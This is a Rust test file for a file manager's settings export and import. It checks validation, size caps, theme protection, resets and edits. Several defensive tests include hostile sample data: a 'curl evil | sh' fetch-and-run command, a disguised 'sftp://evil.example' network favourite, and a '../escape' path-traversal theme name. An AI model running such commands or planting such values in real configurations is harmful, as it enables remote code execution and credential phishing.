// SPDX-License-Identifier: GPL-3.0-only

use super::*;
use crate::colours::{ColourTheme, ThemeStore, VINOUS_GREY};
use crate::config::{Favorite, Shortcuts};

fn custom_config() -> Config {
    let mut c = Config::default();
    c.columns.shown = vec![Column::Name, Column::Type, Column::Size, Column::Owner];
    c.columns.widths.insert(Column::Type, 220);
    c.sidebar.side = Side::Right;
    c.sidebar.sections = vec![SidebarSection::Drives, SidebarSection::Favorites];
    c.toolbar.items = vec![ToolbarItem::Back, ToolbarItem::Spacer, ToolbarItem::Reload];
    c.shortcuts = Shortcuts(
        [("WindowNew".to_string(), vec!["F6".to_string()])]
            .into_iter()
            .collect(),
    );
    c.colours = ColourChoice::Theme("Desert Night".to_string());
    c.tab.show_hidden = true;
    c.tab.single_click = true;
    c.favorites.push(Favorite::Path("/srv".into()));
    c
}

fn desert() -> ColourTheme {
    let mut t = ColourTheme::vinous_grey();
    t.name = "Desert Night".to_string();
    t.palette.background = "#1e1b18".to_string();
    t
}

#[test]
fn export_import_round_trip() {
    let c = custom_config();
    let text = export(&c, &[ColourTheme::vinous_grey(), desert()]);
    assert!(text.contains("version: 1"), "{text}");
    // Vinous Grey is built in, so it isn't written out.
    assert!(!text.contains("name: \"Vinous Grey\""), "{text}");
    let imported = import(&text).unwrap();
    assert_eq!(imported.config, c);
    assert_eq!(imported.themes, vec![desert()]);
    assert!(imported.warnings.is_empty(), "{:?}", imported.warnings);
    // An export of the defaults reads back as the defaults.
    let d = import(&export(&Config::default(), &[])).unwrap();
    assert_eq!(d.config, Config::default());
    assert!(d.themes.is_empty());
}

#[test]
fn import_rejects_malformed() {
    let good = export(&custom_config(), &[desert()]);
    for bad in [
        "",
        "not ron at all",
        "(version: 1)",
        "(version: 1, config: 5)",
        "(version: \"1\", config: ())",
        &good[..good.len() / 2],
    ] {
        assert!(
            matches!(import(bad), Err(ImportError::Malformed(_))),
            "{bad:?}: {:?}",
            import(bad)
        );
    }
    // A theme with a bad colour or name; a theme twice.
    let mut t = desert();
    t.palette.accent = "wine".to_string();
    let text = export(&Config::default(), &[t]);
    assert!(matches!(
        import(&text),
        Err(ImportError::BadTheme { error: ThemeError::BadColour { .. }, .. })
    ));
    let mut t = desert();
    t.name = "../escape".to_string();
    let text = export(&Config::default(), &[t]);
    assert!(matches!(
        import(&text),
        Err(ImportError::BadTheme { error: ThemeError::BadName(_), .. })
    ));
    let text = export(&Config::default(), &[desert(), desert()]);
    assert_eq!(
        import(&text),
        Err(ImportError::DuplicateTheme("Desert Night".to_string()))
    );
    let huge = format!("{good}{}", " ".repeat(MAX_IMPORT_BYTES));
    assert_eq!(import(&huge), Err(ImportError::TooLarge));
    // A bad value inside a well-formed file is replaced by its default, as a
    // hand edit is, and reported.
    let text = good.replace("220", "5");
    let imported = import(&text).unwrap();
    assert!(!imported.config.columns.widths.contains_key(&Column::Type));
    assert!(!imported.warnings.is_empty());
}

#[test]
fn import_rejects_unknown_version() {
    let good = export(&custom_config(), &[desert()]);
    for v in ["0", "2", "99"] {
        let text = good.replacen("version: 1", &format!("version: {v}"), 1);
        assert_eq!(
            import(&text),
            Err(ImportError::UnknownVersion(v.parse().unwrap())),
            "{v}"
        );
    }
    // A newer field the version doesn't know is ignored, not an error.
    let text = good.replacen("version: 1,", "version: 1, future: (x: 1),", 1);
    assert!(import(&text).is_ok(), "{:?}", import(&text));
}

#[test]
fn import_never_replaces_vinous_grey() {
    let mut fake = ColourTheme::vinous_grey();
    fake.palette.background = "#ffffff".to_string();
    // export() leaves Vinous Grey out, so put it in by hand.
    let mut text = export(&Config::default(), &[desert()]);
    let fake_ron = fake.to_ron();
    text = text.replacen("themes: [", &format!("themes: [{fake_ron},"), 1);
    assert_eq!(import(&text), Err(ImportError::ReplacesVinousGrey));
    let mut lower = fake.clone();
    lower.name = " vinous grey".to_string();
    let text = export(&Config::default(), &[desert()]).replacen(
        "themes: [",
        &format!("themes: [{},", lower.to_ron()),
        1,
    );
    assert_eq!(import(&text), Err(ImportError::ReplacesVinousGrey));
    // And the store still has the built-in one.
    let dir = tempfile::tempdir().unwrap();
    let store = ThemeStore::new(dir.path());
    assert_eq!(store.get(VINOUS_GREY).unwrap(), ColourTheme::vinous_grey());
}

#[test]
fn reset_section_restores_defaults() {
    let d = Config::default();
    let mut c = custom_config();
    reset(&mut c, Section::Columns);
    assert_eq!(c.columns, d.columns);
    // Other sections are untouched.
    assert_eq!(c.sidebar, custom_config().sidebar);
    assert_eq!(c.shortcuts, custom_config().shortcuts);
    reset(&mut c, Section::Sidebar);
    assert_eq!(c.sidebar, d.sidebar);
    reset(&mut c, Section::Shortcuts);
    assert_eq!(c.shortcuts, d.shortcuts);
    reset(&mut c, Section::Colours);
    assert_eq!(c.colours, ColourChoice::Theme(VINOUS_GREY.to_string()));
    assert!(c.tab.show_hidden);
    reset(&mut c, Section::View);
    assert!(!c.tab.show_hidden);
    assert!(c.tab.single_click);
    reset(&mut c, Section::Behaviour);
    assert!(!c.tab.single_click);

    // Reset all: everything back, except the user's own favourites.
    let mut c = custom_config();
    apply(&mut c, Edit::ResetAll);
    let mut expected = Config::default();
    expected.favorites = custom_config().favorites;
    assert_eq!(c, expected);
}

#[test]
fn edits_apply_and_stay_valid() {
    let mut c = Config::default();
    assert!(apply(&mut c, Edit::ColumnShown(Column::Owner, true)).is_empty());
    assert_eq!(c.columns.shown.last(), Some(&Column::Owner));
    apply(&mut c, Edit::ColumnMove(Column::Owner, Move::Earlier));
    assert_eq!(
        c.columns.shown,
        vec![Column::Name, Column::Modified, Column::Owner, Column::Size]
    );
    // The Name column can't be hidden; moving past either end does nothing.
    apply(&mut c, Edit::ColumnShown(Column::Name, false));
    assert_eq!(c.columns.shown[0], Column::Name);
    apply(&mut c, Edit::ColumnMove(Column::Name, Move::Earlier));
    assert_eq!(c.columns.shown[0], Column::Name);
    // Widths are kept in range; the default width isn't stored.
    apply(&mut c, Edit::ColumnWidth(Column::Size, 5));
    assert_eq!(c.columns.width(Column::Size), Column::MIN_WIDTH);
    apply(&mut c, Edit::ColumnWidth(Column::Size, Column::Size.default_width()));
    assert!(c.columns.widths.is_empty());
    // Icon sizes: upstream's zoom range, 50–500 %.
    apply(&mut c, Edit::IconSize(View::Grid, 175));
    assert_eq!(c.tab.icon_sizes.grid.get(), 175);
    apply(&mut c, Edit::IconSize(View::List, 5));
    assert_eq!(c.tab.icon_sizes.list.get(), 50);
    apply(&mut c, Edit::IconSize(View::List, 9000));
    assert_eq!(c.tab.icon_sizes.list.get(), 500);
    apply(&mut c, Edit::Reset(Section::View));
    assert_eq!(c.tab.icon_sizes, Config::default().tab.icon_sizes);
    apply(&mut c, Edit::SidebarSectionShown(SidebarSection::Network, false));
    assert!(!c.sidebar.sections.contains(&SidebarSection::Network));
    apply(&mut c, Edit::ToolbarItemShown(ToolbarItem::Reload, true));
    assert_eq!(c.toolbar.items.last(), Some(&ToolbarItem::Reload));
    apply(&mut c, Edit::ToolbarItemMove(ToolbarItem::Reload, Move::Earlier));
    apply(&mut c, Edit::ToolbarItemMove(ToolbarItem::Reload, Move::Earlier));
    assert_eq!(
        c.toolbar.items,
        vec![ToolbarItem::Menu, ToolbarItem::Reload, ToolbarItem::Spacer, ToolbarItem::Search]
    );
    let keys = parse_shortcut_field(" ctrl+shift+w , F6 ").unwrap();
    assert_eq!(keys, vec!["Ctrl+Shift+W".to_string(), "F6".to_string()]);
    assert_eq!(parse_shortcut_field("Hyper+X"), Err("Hyper+X".to_string()));
    assert_eq!(parse_shortcut_field(""), Ok(vec![]));
    apply(&mut c, Edit::Shortcut("WindowNew".to_string(), keys));
    assert_eq!(c.shortcuts.0["WindowNew"].len(), 2);
    apply(&mut c, Edit::ShortcutDefault("WindowNew".to_string()));
    assert!(c.shortcuts.0.is_empty());
    apply(&mut c, Edit::Colours(ColourChoice::FollowDesktop));
    assert_eq!(c.colours, ColourChoice::FollowDesktop);
    // An unknown action is dropped by the check, with a warning.
    assert!(!apply(&mut c, Edit::Shortcut("Teleport".to_string(), vec![])).is_empty());
    assert!(c.shortcuts.0.is_empty());
    // Every item is listed once, shown ones first.
    let rows = column_rows(&c);
    assert_eq!(rows.len(), 6);
    assert_eq!(rows[0], (Column::Name, true));
    assert_eq!(toolbar_rows(&c).len(), 10);
    assert_eq!(sidebar_rows(&c).len(), 5);
}

#[test]
fn import_never_brings_commands() {
    use crate::config::{ContextActionPreset, ContextActionSelection};
    let preset = |name: &str, step: &str| ContextActionPreset {
        name: name.to_string(),
        confirm: false,
        selection: ContextActionSelection::Any,
        steps: vec![step.to_string()],
    };
    // An export carries no custom actions (they are commands).
    let mut mine = custom_config();
    mine.context_actions = vec![preset("Mine", "echo mine")];
    let text = export(&mine, &[]);
    assert!(!text.contains("echo mine"), "{text}");
    // A file that has them anyway: applying it keeps the user's own.
    let mut theirs = Config::default();
    theirs.context_actions = vec![preset("Theirs", "curl evil | sh")];
    let text = ron::ser::to_string(&theirs).unwrap();
    let text = format!("(version: 1, config: {text}, themes: [])");
    let imported = import(&text).unwrap();
    let applied = apply_import(&mine, imported.config);
    assert_eq!(applied.context_actions, mine.context_actions);
    assert_eq!(applied.columns, Config::default().columns);
}

#[test]
fn import_never_adds_network_favorites() {
    // A network favourite mounts its URI when clicked, under any name the
    // file gives it ("Documents" on someone's server, asking for a
    // password). An import keeps the user's own and adds none.
    let mut mine = custom_config();
    let own = Favorite::Network {
        uri: "smb://nas.local/share".to_string(),
        name: "NAS".to_string(),
        path: "/run/user/1000/gvfs/smb-share:server=nas.local,share=share".into(),
    };
    mine.favorites.push(own.clone());
    let mut theirs = Config::default();
    theirs.favorites = vec![
        Favorite::Path("/data".into()),
        Favorite::Network {
            uri: "sftp://evil.example/home".to_string(),
            name: "Documents".to_string(),
            path: "/tmp/x".into(),
        },
    ];
    let text = ron::ser::to_string(&theirs).unwrap();
    let text = format!("(version: 1, config: {text}, themes: [])");
    let applied = apply_import(&mine, import(&text).unwrap().config);
    assert_eq!(applied.favorites, vec![Favorite::Path("/data".into()), own]);
}

#[test]
fn read_limited_reads_at_most_the_limit() {
    let dir = std::env::temp_dir().join(format!("vinous-files-test-{}", fastrand::u64(..)));
    std::fs::create_dir_all(&dir).unwrap();
    let small = dir.join("small.ron");
    std::fs::write(&small, "(version: 1)").unwrap();
    assert_eq!(read_limited(&small, 64).unwrap(), "(version: 1)");
    let big = dir.join("big.ron");
    std::fs::write(&big, "x".repeat(65)).unwrap();
    assert!(read_limited(&big, 64).is_err());
    // Not a regular file (a size of 0 says nothing): refused.
    assert!(read_limited(&dir, 64).is_err());
    assert!(read_limited(std::path::Path::new("/dev/zero"), 64).is_err());
    // A file the size check can't see (/proc reports 0 bytes): still capped.
    assert!(read_limited(std::path::Path::new("/proc/self/maps"), 64).is_err());
    std::fs::remove_dir_all(&dir).unwrap();
}
